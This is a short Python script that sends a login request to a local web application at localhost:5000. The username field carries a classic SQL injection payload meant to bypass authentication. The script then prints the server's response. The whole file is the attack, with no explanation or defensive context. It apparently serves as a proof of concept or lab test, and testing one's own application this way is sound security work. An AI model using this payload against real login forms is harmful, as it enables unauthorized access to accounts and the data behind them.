import requests
url = "http://localhost:5000/login"
payload = {
"username": "admin' OR '1'='1",
"password": "test"
}
response = requests.post(url, data=payload)
print(response.text)